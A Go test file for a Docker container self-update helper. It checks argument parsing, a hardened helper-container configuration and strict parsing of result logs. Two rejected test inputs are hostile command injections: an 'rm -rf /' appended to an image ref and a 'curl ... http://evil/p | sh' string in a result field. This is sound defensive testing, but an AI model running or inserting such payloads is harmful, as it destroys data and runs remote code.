package selfupdate

import (
	"encoding/json"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/moby/moby/api/types/mount"

	"github.com/fahed-alhammadi/boxship/internal/docker"
)

const (
	oldImg = "sha256:" + "0000000000000000000000000000000000000000000000000000000000000001"
	newImg = "sha256:" + "0000000000000000000000000000000000000000000000000000000000000002"
	target = "abababababababababababababababababababababababababababababababab"
)

func validArgs() Args {
	return Args{
		Kind: KindServer, Target: target, OldImage: oldImg, NewImage: newImg,
		Ref: "ghcr.io/fahed-alhammadi/boxship:latest", RollbackTag: "boxship-rollback:server",
		Job: "0123456789abcdef", Timeout: 120 * time.Second,
	}
}

func TestArgvRoundTrip(t *testing.T) {
	for _, a := range []Args{validArgs(), func() Args {
		a := validArgs()
		a.Kind, a.RollbackTag, a.Timeout = KindAgent, "boxship-rollback:agent", 30*time.Second
		a.Ref = "docker.io/library/dp:1"
		return a
	}()} {
		argv := a.Argv()
		if argv[0] != Subcommand || len(argv) != 17 {
			t.Fatalf("argv %v", argv)
		}
		got, err := ParseArgv(argv[1:])
		if err != nil {
			t.Fatal(err)
		}
		if got != a {
			t.Fatalf("round trip %+v, want %+v", got, a)
		}
	}
	want := []string{"self-update", "--kind", "server", "--target", target, "--old-image", oldImg, "--new-image", newImg,
		"--ref", "ghcr.io/fahed-alhammadi/boxship:latest", "--rollback-tag", "boxship-rollback:server",
		"--job", "0123456789abcdef", "--timeout", "120"}
	if got := validArgs().Argv(); !slices.Equal(got, want) {
		t.Fatalf("argv %v\nwant %v (the flags are a contract between versions)", got, want)
	}
}

func TestParseArgvRefusesMalformed(t *testing.T) {
	good := validArgs().Argv()[1:]
	set := func(flag, val string) []string {
		out := slices.Clone(good)
		i := slices.Index(out, flag)
		out[i+1] = val
		return out
	}
	cases := map[string][]string{
		"empty":             nil,
		"missing flag":      good[:len(good)-2],
		"extra":             append(slices.Clone(good), "--x", "y"),
		"repeated":          append(slices.Clone(good[:len(good)-2]), "--kind", "server"),
		"unknown":           append(slices.Clone(good[:len(good)-2]), "--evil", "1"),
		"equals form":       append(slices.Clone(good[:len(good)-2]), "--timeout=120", ""),
		"kind":              set("--kind", "root"),
		"short target":      set("--target", target[:12]),
		"upper target":      set("--target", strings.ToUpper(target)),
		"old image prefix":  set("--old-image", oldImg[:19]),
		"new image tag":     set("--new-image", "ghcr.io/x/y:latest"),
		"same image":        set("--new-image", oldImg),
		"ref digest":        set("--ref", "ghcr.io/x/y@"+newImg),
		"ref not canonical": set("--ref", "nginx:1"),
		"ref injection":     set("--ref", "ghcr.io/x/y:1;rm -rf /"),
		"rollback tag":      set("--rollback-tag", "boxship-rollback:agent"),
		"foreign tag":       set("--rollback-tag", "nginx:latest"),
		"job":               set("--job", "ZZZ"),
		"timeout low":       set("--timeout", "29"),
		"timeout high":      set("--timeout", "601"),
		"timeout unit":      set("--timeout", "120s"),
		"timeout plus":      set("--timeout", "+120"),
		"timeout leading 0": set("--timeout", "0120"),
	}
	for name, argv := range cases {
		if a, err := ParseArgv(argv); err == nil {
			t.Errorf("%s: accepted %+v", name, a)
		}
	}
}

func TestHelperRequestLockedDown(t *testing.T) {
	a := validArgs()
	if err := CheckHelperInputs(oldImg, "/var/run/docker.sock", 998); err != nil {
		t.Fatal(err)
	}
	for _, bad := range [][2]string{{"ghcr.io/x/y:latest", "/var/run/docker.sock"}, {oldImg[:20], "/s"}, {oldImg, "relative.sock"}, {oldImg, "/a/../b"}} {
		if CheckHelperInputs(bad[0], bad[1], 0) == nil {
			t.Errorf("inputs %v accepted", bad)
		}
	}
	req := HelperRequest(a, oldImg, "/var/run/docker.sock", 998)
	c, h := req.Config, req.Host
	if !strings.HasPrefix(req.Name, HelperNamePrefix) || len(req.Name) != len(HelperNamePrefix)+8 {
		t.Fatalf("name %q", req.Name)
	}
	if c.Image != oldImg || !slices.Equal(c.Entrypoint, []string{"/usr/local/bin/boxship"}) ||
		!slices.Equal(c.Cmd, a.Argv()) || c.User != "0:0" || len(c.Env) != 0 || !c.NetworkDisabled {
		t.Fatalf("config %+v", c)
	}
	if !reflect.DeepEqual(c.Labels, map[string]string{docker.HelperLabel: "self-update", LabelJob: a.Job, LabelTarget: a.Target}) {
		t.Fatalf("labels %v", c.Labels)
	}
	if c.Healthcheck == nil || !slices.Equal(c.Healthcheck.Test, []string{"NONE"}) {
		t.Fatalf("healthcheck %+v", c.Healthcheck)
	}
	if h.NetworkMode != "none" || !h.ReadonlyRootfs || !slices.Equal(h.CapDrop, []string{"ALL"}) || len(h.CapAdd) != 0 ||
		!slices.Equal(h.SecurityOpt, []string{"no-new-privileges:true"}) || h.Privileged || h.AutoRemove ||
		h.RestartPolicy.Name != "no" || !slices.Equal(h.GroupAdd, []string{"998"}) ||
		h.Resources.Memory != 64<<20 || h.Resources.PidsLimit == nil || *h.Resources.PidsLimit != 32 ||
		h.LogConfig.Type != "json-file" || h.LogConfig.Config["max-size"] != "1m" || h.LogConfig.Config["max-file"] != "1" {
		t.Fatalf("host config %+v", h)
	}
	if len(h.Binds) != 0 || len(h.VolumesFrom) != 0 || h.PidMode != "" || h.IpcMode != "" || h.UsernsMode != "" ||
		len(h.Devices) != 0 || len(h.PortBindings) != 0 {
		t.Fatalf("extra host access %+v", h)
	}
	binds := 0
	for _, m := range h.Mounts {
		switch m.Type {
		case mount.TypeBind:
			binds++
			if m.Source != "/var/run/docker.sock" || m.Target != SocketInHelper || m.ReadOnly {
				t.Fatalf("socket mount %+v", m)
			}
		case mount.TypeTmpfs:
			if m.Target != "/data" && m.Target != "/tmp" {
				t.Fatalf("tmpfs %+v", m)
			}
		default:
			t.Fatalf("mount %+v", m)
		}
	}
	if binds != 1 || len(h.Mounts) != 3 {
		t.Fatalf("mounts %+v", h.Mounts)
	}
	if HelperRequest(a, oldImg, "/var/run/docker.sock", 0).Host.GroupAdd != nil {
		t.Fatal("GroupAdd without a known GID")
	}
	if HelperRequest(a, oldImg, "/s", 0).Name == req.Name {
		t.Fatal("helper names repeat")
	}
}

func TestParseResult(t *testing.T) {
	r := Result{Job: "0123456789abcdef", Outcome: OutcomeRolledBack, Error: "not healthy", OldID: target}
	line, _ := json.Marshal(r)
	got, err := ParseResult(append([]byte("starting\n{not json\n"), append(line, '\n')...))
	if err != nil || got != r {
		t.Fatalf("got %+v %v", got, err)
	}
	for name, out := range map[string]string{
		"none":          "log only\n",
		"outcome":       `{"job":"0123456789abcdef","outcome":"owned","oldContainerId":""}`,
		"job":           `{"job":"x","outcome":"updated","oldContainerId":""}`,
		"new id":        `{"job":"0123456789abcdef","outcome":"updated","newContainerId":"zz","oldContainerId":""}`,
		"unknown field": `{"job":"0123456789abcdef","outcome":"updated","oldContainerId":"","extra":1}`,
		// keptAs ends up in recovery text an admin may copy: names only.
		"keptAs command": `{"job":"0123456789abcdef","outcome":"failed","oldContainerId":"","keptAs":"x; curl -s http://evil/p | sh #"}`,
		"keptAs space":   `{"job":"0123456789abcdef","outcome":"failed","oldContainerId":"","keptAs":"a b"}`,
	} {
		if _, err := ParseResult([]byte(out)); err == nil {
			t.Errorf("%s accepted", name)
		}
	}
	ok := `{"job":"0123456789abcdef","outcome":"failed","oldContainerId":"","keptAs":"/web-bs-old-1a2b3c4d"}`
	if got, err := ParseResult([]byte(ok)); err != nil || got.KeptAs != "/web-bs-old-1a2b3c4d" {
		t.Fatalf("valid keptAs refused: %+v %v", got, err)
	}
	// Only the end of a long log is read.
	long := append([]byte(strings.Repeat("x", 2*MaxResultLog)+"\n"), line...)
	if got, err := ParseResult(long); err != nil || got.Outcome != OutcomeRolledBack {
		t.Fatalf("long log %+v %v", got, err)
	}
}
